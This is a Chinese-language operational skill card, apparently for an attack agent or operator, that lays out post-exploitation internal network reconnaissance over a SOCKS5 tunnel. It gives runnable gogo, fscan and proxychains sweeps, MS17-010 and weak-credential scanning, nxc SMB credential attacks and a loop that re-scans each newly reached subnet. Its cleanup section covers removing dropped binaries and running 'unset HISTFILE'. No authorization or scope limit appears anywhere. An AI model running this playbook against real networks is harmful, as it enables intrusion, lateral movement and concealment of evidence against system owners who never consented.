---
name: internal-pivot-scan
aliases: ["socks5通了开始扫内网", "不知道内网有几个网段", "内网扫出一堆资产往哪放", "隧道通了先从哪台摸起"]
description: >-
  隧道已经通、要开始摸内网时用。触发：`socks5://127.0.0.1:1080` 能访问内网、拿到一段 10.x/172.x 但不知道里面有谁、
  想确认"内网还有几个网段"、扫出来的资产不知道往哪落。四段推进（收集→梳理→发现→利用），
  每段有固定落库位置，每发现一个新网段就回流重跑一轮。
group: postexp
chain_stage: ⑪ 拿权后·内网
absorbed:
  - gogo-scan
  - fscan-scan
  - internal-recon（Phase 1–5 + 多网卡 pivot）
  - netspy-recon（网段发现部分）
  - 内网四段：收集→梳理→发现→利用
version: 1.0.0
---

# 内网四段推进（有隧道之后）

## 一、触发信号

- `curl -x socks5h://127.0.0.1:1080 http://<INNER>/` 已经出 200（隧道在手，见 `tunnel-c2`）。
- 手上只有一段网段号（`10.10.10.0/24`），没有存活表、没有端口表、没有指纹。
- `ifconfig` / `ip route` 在跳板机上看到两个以上网段、或 ARP 表条目远超当前段。
- 返回码级信号：扫端口全是 `filtered`（多半是走了 socks 原始包，见 §五.2）；`fscan` 一行结果都没有。
- 报错文案：`dial tcp: i/o timeout`、`no route to host`、`connection reset by peer`（内网 IPS 在掐）。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `reach-confirmed` | 某个内网 IP 的某个端口**三次重试稳定**回包（`bash /dev/tcp` 或 `nmap -sT` 均回 open），且能从两个独立手段互证（TCP connect + 应用层响应） | 单次 `open` 不算，要求稳定性 + 双证 |
| `reach-unverified` | 只回一次 open、或只有 ICMP 回声、或只有 `fscan` 单行 `alive` | 进资产台账，不标 live |
| `reach-hint` | 只拿到网段号/主机名/DNS 后缀，没有任何端口证据 | 记来源（ARP / DNS / 域信息 / 日志） |
| `false-positive` | 把跳板机自己、把网关、把 NAT 出口当成"新资产"；或 socks 下 `filtered` 被记成 dead | 记排除原因 |

硬门槛：**一个网段没被 `nmap -sT`/`fscan` 打出至少 1 台存活，就不许判定"该段无资产"**——先怀疑自己的通道（§五.2）。

## 三、命令（四段，每段都有固定落地位置）

### 段 0：量位置（不量就选错扫描方式）

```bash
# [跳板机 / 目标侧] 双网卡、路由、DNS、ARP —— 这段决定"还能往哪走"
ip addr; ip route; cat /etc/resolv.conf; arp -a; cat /etc/hosts
ipconfig /all; route print; arp -a; net view /domain          # Windows 跳板
ls /var/run/netns/ 2>/dev/null; docker ps 2>/dev/null         # 容器里的"假内网"
```

### 段 ① 收集：gogo 铺面（重指纹，不重爆破）

```bash
# 优先在跳板机上直接跑（socks 下原始包扫不准，见 §五.2）
./gogo -i 10.10.10.0/24 -p top1000 -t 800 --filter -o /work/01-recon/10.10.10.0_24.json -f json
# 只在攻击机跑时：proxychains 包 TCP connect 类扫描
proxychains4 -f /etc/proxychains4.conf ./gogo -i 10.10.10.0/24 -p 22,80,443,445,3389,5985 -o /work/01-recon/socks.json -f json
# 关键信息提取（title / cert / JWT / 邮箱 / 身份证）—— 这一段的主要产出
jq -r '.[] | [.ip,.port,.framework,.title] | @tsv' /work/01-recon/10.10.10.0_24.json | sort -u | tee /work/01-recon/fp.tsv
```

**段 ① 落哪**：`<RUN>/01-recon/<cidr>.json`（原始）+ `fp.tsv`（指纹素表）+ **资产库 upsert**（ip / port / service / fingerprint / provenance=active / tool=gogo）。

### 段 ② 梳理：一条一条过，排序"先打谁"

```bash
# 每个资产给 priority / potential / reason 三列，全部落库，不许只留"看着好打的"
awk -F'\t' '!seen[$1]++{print $1}' /work/01-recon/fp.tsv | tee /work/02-triage/hosts.txt
# 关键端口命中 → 直接抬优先级
for h in $(cat /work/02-triage/hosts.txt); do
  for p in 88 389 445 1433 3306 3389 5985 6379 9200; do
    timeout 2 bash -c "echo >/dev/tcp/$h/$p" 2>/dev/null && echo -e "$h\t$p\tkey" >> /work/02-triage/keyports.tsv
  done
done
```

**段 ② 落哪**：`<RUN>/02-triage/keyports.tsv` + **资产库 assess**（priority=high/medium/low、potential、reason）。

### 段 ③ 发现：fscan 打点（弱口令 / 未授权 / 高危）

```bash
# 走隧道（fscan 原生支持 socks5）
fscan -h 10.10.10.0/24 -socks5 127.0.0.1:1080 -nopoc -o /work/03-vuln/scan_alive.txt
# 有阵地后直接上跳板机跑全量（快一个数量级）
./fscan -h 10.10.10.0/24 -p 21,22,80,135,139,443,445,1433,3306,3389,5432,5985,6379,8080,9200 \
  -o /work/03-vuln/fscan_full.txt -t 600 -time 3
# 只打单面（省噪声）
./fscan -h 10.10.10.0/24 -m ms17010 -o /work/03-vuln/ms17010.txt
./fscan -h 10.10.10.0/24 -m netbios -o /work/03-vuln/netbios.txt      # 域控识别
# 命中项回灌资产 surface，交给漏洞卡
grep -E '\[(\+|-)\]' /work/03-vuln/fscan_full.txt | tee /work/03-vuln/hits.txt
```

**段 ③ 落哪**：`<RUN>/03-vuln/*.txt` + **漏洞库 add**（每条带 evidence=命中行、status=candidate，验证后改 confirmed）。

### 段 ④ 利用：只打上面已排序 + 已验证的

```bash
# 逐条兑现（具体命令归下游卡），这里只做"打完回流"的动作
nxc smb 10.10.10.20 -u <USER> -p '<PASS>' --continue-on-success | tee -a /work/04-exploit/smb.txt
# 拿到新主机 → 立刻回段 0/段 ①（这就是回流，不是回到段 ③）
```

**段 ④ 落哪**：`<RUN>/04-exploit/<host>.txt` + **凭据库 add** + **访问会话 add** + 攻击链 step（tool=命令原文、result=回显）。

### 段 ⑤ 新网段回流（不回流 = 只打了一层）

```bash
# 每次拿到新 shell：先看它能看到什么段，再决定是否重跑
ip route | awk '/^10\.|^172\.|^192\.168\./' | awk '{print $1}' | sort -u
# 新网段立刻入队（去重后再跑）
cat /work/00-scope/segments_done.txt 2>/dev/null | sort -u > /tmp/done
ip route | awk '/^10\.|^172\.|^192\.168\./{print $1}' | sort -u > /tmp/now
comm -13 /tmp/done /tmp/now | tee -a /work/00-scope/segments_todo.txt
# 对 todo 里的每段，从段 ① 重跑一轮（不是只扫一遍段 ②）
while read -r seg; do
  ./gogo -i "$seg" -p top1000 --filter -o "/work/01-recon/$(echo "$seg" | tr '/.' '__').json" -f json
  echo "$seg" >> /work/00-scope/segments_done.txt
done < /work/00-scope/segments_todo.txt
```

**段 ⑤ 落哪**：`<RUN>/00-scope/segments_done.txt`（已扫）+ `segments_todo.txt`（待扫）+ 资产库 timeline（按天看有没有断层）。

### 段 ⑥ 收口核对（四段都跑完才叫"摸完"）

```bash
# 三个计数必须自洽：段数 × 存活数 × 已测数
wc -l < /work/00-scope/segments_done.txt
grep -c alive /work/03-vuln/scan_alive.txt
awk -F'\t' '{print $1}' /work/02-triage/keyports.tsv | sort -u | wc -l
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 存活 + 端口 + 指纹表 | 逐条评估易打性、排序 | `priority-triage` |
| 指纹命中已知产品版本 | 打 Nday/1day（先查知识库与 nuclei 模板） | `port-service-fingerprint` → 对应产品包 |
| 445/135/5985/3389 可达 + 有凭据 | 横向 | `lateral-movement` |
| 88 + 389 + 445 同主机 | 判为域控，转域面 | `ad-domain-dominance` |
| 内网 Web（80/8080/443） | 逐条过接口与未授权 | `content-discovery`、`js-spa-api-contract` |
| 内网有数据库（1433/3306/6379/9200） | 弱口令/未授权直取 | `db-privesc`、`object-storage-unauth` |
| 新网段不会自己出现 | 先补拓扑（双网卡/路由/信任关系） | `host-topology-recon` → 回本卡段 ⑤ |

## 五、常见假阴性（这四条会直接把内网判成空）

1. **在 socks 上跑 SYN/ICMP 扫描**：原始包不走 socks，`nmap` 默认 `-sS` 结果整段 `filtered`；必须 `-sT -Pn`，或把扫描器丢跳板机。
2. **只扫默认端口列表**：`fscan` 默认不含 5985/9200/6379 之外的很多高价值端口（还漏 8080 变体、10000+ 的管理面）；关键段至少 `-p top1000` 或显式补 `-pa 5985,8000-8100,9000,10000`。
3. **扫完不等就下结论**：`/16` 段 fscan 默认并发下没跑完就 Ctrl-C，结果只覆盖前几个 /24；看输出行数与 `-time` 设置再判。
4. **ICMP 全封 → 判"网段没人"**：很多内网关 ping。存活判定必须用 TCP connect 兜底（`nmap -Pn -sT` 或 `bash /dev/tcp` 逐端口探）。
5. **容器/overlay 段当"新内网"**：`172.17.0.0/16`、`10.244.0.0/16` 常是 docker/calico；没有跨节点在途证据就不算边界推进。
6. **ARP 表当资产表**：ARP 有记录 ≠ 该 IP 现在还活着（缓存可老化）；必须 TCP 复核。

## 六、清理与留痕

- 扫描器落盘位置与命名统一：`/work/01-recon`、`/work/02-triage`、`/work/03-vuln`、`/work/04-exploit`，跑完打包带走、跳板机上删原目录。
- 跳板机上跑完立刻删二进制（`rm -f /tmp/fscan /tmp/gogo`）与中间结果；`unset HISTFILE`。
- 四段每段都要留一条**可复现**记录：命令原文（含参数）、输出文件路径、命中行摘要；只写"扫完了"等于没做。
- 段 ⑤ 的 `segments_done.txt` 是"内网摸到哪"的唯一凭证，报告里网段数直接取它的行数。
- 发现被 IPS 掐（`connection reset` 成片）时先降并发（`-t 200`、`-time 5`）并记一条噪声事件，不要静默丢结果。

## 七、与相邻卡的分工

`tunnel-c2` 修路，本卡在内网**铺面并排序**；具体某个漏洞怎么打、某台机器怎么拿权限，全部交给下游的漏洞/利用卡，本卡只负责"让内网没有暗格"。
